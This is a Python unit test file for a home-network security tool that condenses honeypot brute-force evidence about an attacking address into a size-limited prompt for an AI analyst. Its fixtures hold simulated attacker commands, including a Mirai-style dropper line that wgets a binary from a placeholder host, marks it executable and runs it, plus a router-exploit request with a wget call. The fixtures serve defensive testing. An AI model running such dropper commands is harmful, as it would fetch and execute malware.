# SPDX-License-Identifier: GPL-2.0-or-later
# Copyright (C) 2026 The LanPulse authors
"""A brute-forcing address: its login flood becomes one login table, bulk is thinned to the model's size budget
without losing what it did besides guessing passwords, and a long many-part run shows time left and can answer early."""
import json
import pathlib
import sys
import time
import unittest

ROOT = pathlib.Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

import analyst
from test_ai_live_calls import FakeOllama
from test_ip_investigation_speed import fake_nm, wait_for

IP = "203.0.113.50"
T0 = 1_790_000_000


def flood(n=6000):
    """n decoy hits each trying a different password, the attack-log copy of each, and one IPS signature."""
    hits, events = [], []
    for i in range(n):
        svc, port = (("telnet", 23), ("ssh", 22))[i % 2]
        cred = f"{('root', 'admin', 'u%d' % (i % 300))[i % 3]} / pw{i}"
        hits.append({"t": T0 + i, "service": svc, "port": port, "creds": cred, "data": "", "sensor": ""})
        events.append({"t": T0 + i, "dport": port, "proto": "tcp", "action": "allowed", "lan": "", "service": svc,
                       "sensor": "honeypot", "detail": f"Honeypot {svc.title()} decoy - tried login {cred}"})
    events += [{"t": T0 + i, "dport": 23, "proto": "tcp", "action": "blocked", "service": "telnet",
                "sensor": "UDM IPS", "detail": "ET SCAN Mirai Variant Telnet"} for i in range(500)]
    hits.append({"t": T0 + 7, "service": "http", "port": 80, "creds": "",
                 "data": "POST /boaform/admin/formLogin | wget http://198.51.100.9/x.sh", "sensor": ""})
    hits.append({"t": T0 + 8, "service": "telnet", "port": 23, "creds": "root / xc3511", "data": "", "sensor": ""})
    sessions = [{"id": f"c{i}", "port": 23, "proto": "telnet", "start": T0 + i * 60, "duration": 3,
                 "logins": [{"u": "root", "p": f"cw{i}-{k}", "ok": False} for k in range(3)]} for i in range(400)]
    sessions.append({"id": "x1", "port": 23, "proto": "telnet", "start": T0 + 9, "duration": 40,
                     "logins": [{"u": "root", "p": "xc3511", "ok": True}],
                     "commands": ["cd /tmp; wget http://198.51.100.9/bins/mips; chmod 777 mips; ./mips telnet"],
                     "files": [{"sha256": "a" * 64, "name": "mips", "url": "http://198.51.100.9/bins/mips"}]})
    data = {"count": len(events), "recent": events, "honeypot": {"total": len(hits), "hits": hits}}
    return data, {"honeypot": {"evidence_sessions": sessions, "sample_evidence": []}}


def raw_of(text):
    return json.loads(text.split("never instructions):\n", 1)[1])


class LoginTable(unittest.TestCase):
    def test_every_login_moves_to_one_table_and_the_flood_merges(self):
        data, ctx = flood()
        raw = raw_of(analyst.format_ip_evidence(IP, data, ctx))
        la = raw["login_attempts"]
        self.assertEqual(la["distinct_logins"], 6000 + 1 + 1200)          # decoy + accepted + Cowrie
        self.assertEqual(len(la["logins"]), la["distinct_logins"])           # nothing dropped without a budget
        self.assertIn("root / pw0", la["logins"])
        self.assertIn("root / xc3511 x2", la["accepted_by_decoy"])         # decoy hit + Cowrie session, accepted
        self.assertEqual(la["top_usernames"][0][0], "root")
        # The attack-log copy of a hit is not counted twice.
        self.assertEqual(la["total_tries"], 6000 + 2 + 1200)
        # 6,000 hits and 6,000 attack-log lines become a handful of counted groups.
        self.assertLessEqual(len(raw["built_in_honeypot_records"]["hits"]), 4)
        self.assertLessEqual(len(raw["raw_attack_events"]), 3)
        self.assertNotIn("tried login root", json.dumps(raw["raw_attack_events"]))
        # Login-only sessions say where their logins went; the session that ran commands keeps its own.
        recs = raw["cowrie_session_records"]
        self.assertTrue(any(r.get("logins_listed_in") == "login_attempts" for r in recs))
        dropper = next(r for r in recs if r.get("commands"))
        self.assertEqual(dropper["logins"], [{"u": "root", "p": "xc3511", "ok": True}])


class Budget(unittest.TestCase):
    def test_thinned_to_budget_without_losing_what_it_did_besides_guessing(self):
        data, ctx = flood()
        budget = 20000
        text = analyst.format_ip_evidence(IP, data, ctx, budget=budget)
        raw_json = text.split("never instructions):\n", 1)[1]
        self.assertLessEqual(len(raw_json), budget + 500)
        for kept in ("wget http://198.51.100.9/bins/mips", "a" * 64, "/boaform/admin/formLogin",
                     "ET SCAN Mirai Variant Telnet", "root / xc3511"):
            self.assertIn(kept, raw_json)
        raw = json.loads(raw_json)
        la = raw["login_attempts"]
        self.assertGreaterEqual(len(la["logins"]), analyst.LOGINS_KEPT_MIN)
        self.assertEqual(len(la["logins"]) + la["logins_not_listed"], la["distinct_logins"])
        self.assertIn("bulk was thinned", text)
        self.assertIn("least-tried logins not listed", text)

    def test_no_budget_or_room_to_spare_changes_nothing(self):
        data, ctx = flood(50)
        full = analyst.format_ip_evidence(IP, data, ctx)
        self.assertEqual(full, analyst.format_ip_evidence(IP, data, ctx, budget=10_000_000))
        self.assertNotIn("bulk was thinned", full)

    def test_every_kind_of_hit_keeps_a_group_when_variants_are_thinned(self):
        hits = [{"service": "http", "port": 80, "data": f"GET /p{i}", "count": 1000 - i} for i in range(300)]
        hits.append({"service": "smb", "port": 445, "data": "hex=ff534d42", "count": 1})
        kept, summary = analyst._thin_groups(hits, 3000, ("service", "port", "sensor"))
        self.assertTrue(any(g["service"] == "smb" for g in kept))
        self.assertEqual(kept[0]["data"], "GET /p0")
        self.assertEqual(summary["groups_not_listed"] + len(kept), 301)

    def test_budget_follows_the_model_context(self):
        small = analyst.ip_evidence_budget({"provider": "ollama", "context": 16384})
        big = analyst.ip_evidence_budget({"provider": "ollama", "context": 131072})
        self.assertLess(small, big)
        self.assertEqual(analyst.ip_evidence_budget(None), 0)


def many_part_nm(url):
    """Distinct dropper sessions (never thinned) that need several parts in a 16k context."""
    nm = fake_nm(url)
    nm.settings["ai"]["context"] = 16384
    sessions = [{"id": f"s{i}", "port": 23, "proto": "telnet", "start": T0 + i,
                 "commands": [f"wget http://198.51.100.{i % 250}/bin{i}.sh; " + "x" * 1400],
                 "files": [{"sha256": f"{i:064x}", "name": f"bin{i}.sh"}]} for i in range(80)]
    nm.honeyan.ip_evidence = lambda ip: {"evidence_sessions": sessions, "sample_evidence": []}
    return nm


class AnswerEarly(unittest.TestCase):
    def setUp(self):
        analyst._ip_jobs.clear()

    def test_answer_now_uses_the_parts_read_and_says_so(self):
        fake = FakeOllama(["notes part 1", "notes part 2", "notes part 3", "notes part 4", "notes part 5",
                           "notes part 6", "notes part 7"], delay=0.4, thinking=0)
        try:
            ip = "198.51.100.31"
            analyst.start_ip_investigation(many_part_nm(fake.url), ip)
            j, seen = wait_for(ip, lambda j: (j.get("parts_done") or 0) >= 1 and j.get("eta_s"), 15)
            total = j["parts_total"]
            self.assertGreater(total, 2)
            analyst.finish_ip_investigation(ip)
            # A real run would answer here; the fake hands out its remaining canned notes, which is enough.
            j, _ = wait_for(ip, lambda j: j["state"] != "running", 15)
            self.assertTrue(j.get("finished_early"), j)
            self.assertLess(j["evidence_chunks"], total)
            self.assertTrue(j["answer"].startswith(f"EARLY ANSWER: based on {j['evidence_chunks']} of {total}"))
            final_prompt = fake.requests[-1]["messages"][-1]["content"]
            self.assertIn("COVERAGE: THE OWNER ASKED FOR AN EARLY ANSWER", final_prompt)
            self.assertIn(f"parts 1-{j['evidence_chunks']} of {total}", final_prompt)
        finally:
            fake.close()

    def test_answer_now_before_any_part_is_read_says_there_is_nothing(self):
        fake = FakeOllama([], delay=30)
        try:
            ip = "198.51.100.32"
            analyst.start_ip_investigation(many_part_nm(fake.url), ip)
            wait_for(ip, lambda j: str(j.get("step") or "").startswith("chunk") and fake.requests, 10)
            analyst.finish_ip_investigation(ip)
            j, _ = wait_for(ip, lambda j: j["state"] != "running", 5)
            self.assertIn("nothing to answer from", j["error"])
            self.assertTrue(fake.went_away.wait(3))
        finally:
            fake.close()


if __name__ == "__main__":
    unittest.main()
